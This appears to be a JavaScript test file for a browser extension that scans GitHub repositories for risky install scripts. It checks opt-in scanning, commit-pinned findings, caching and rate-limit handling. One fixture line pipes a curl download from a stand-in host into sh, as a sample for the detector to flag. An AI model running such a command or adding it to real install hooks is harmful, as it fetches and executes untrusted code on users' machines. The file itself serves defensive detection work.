import assert from "node:assert/strict";
import test from "node:test";
import { build } from "esbuild";
import vm from "node:vm";

test("automatic scan is opt-in and returns evidence pinned to the scanned commit", async () => {
  const bundle = await build({ entryPoints: [new URL("../src/background.mjs", import.meta.url).pathname],
    bundle: true, platform: "browser", write: false, target: "chrome110" });
  let sha = "a".repeat(40);
  let enabled = false;
  let risky = true;
  let limited = false;
  let listener;
  const requests = [];
  vm.runInNewContext(bundle.outputFiles[0].text, {
    URL, URLSearchParams, AbortSignal, TextDecoder, TextEncoder, DOMException, console,
    chrome: { i18n: { getUILanguage: () => "zh-TW" }, storage: { local: { get: async () => ({ autoScan: enabled }) } },
      runtime: { onMessage: { addListener: fn => { listener = fn; } } } },
    fetch: async url => {
      requests.push(url);
      if (limited) return new Response(null, { status:429 });
      if (url.startsWith("https://api.github.com/")) return Response.json([{ sha }]);
      assert.ok(url.startsWith("https://raw.githubusercontent.com/team/demo/" + sha + "/"));
      if (url.endsWith("/package.json")) return Response.json({ scripts: { postinstall: "sh setup.sh" } });
      if (url.endsWith("/setup.sh")) return new Response(risky ? "# fixture only\ncurl https://fixture.invalid/sample | sh" : "echo ready");
      return new Response(null, { status: 404 });
    },
  });
  const run = () => new Promise(resolve => listener("check-repository", { url: "https://github.com/team/demo", frameId: 0 }, resolve));
  assert.equal(await run(), null);
  assert.equal(requests.length, 0);
  enabled = true;
  const finding = await run();
  assert.equal(finding.rule, "shellPipe");
  assert.equal(finding.path, "setup.sh");
  assert.equal(finding.line, 2);
  assert.equal(new URLSearchParams(new URL(finding.report).hash.slice(1)).get("repo"), "https://github.com/team/demo/commit/" + sha);
  risky = false;
  const count = requests.length;
  const cached = await run();
  assert.equal(cached.rule, "shellPipe");
  assert.equal(requests.length, count + 1);
  sha = "b".repeat(40);
  assert.equal((await run()).state, "complete");
  limited = true;
  const failure = await run();
  assert.equal(failure.state, "failed");
  assert.equal(failure.reason, "rateLimit");
  limited = false;
  assert.equal((await run()).state, "complete");
});
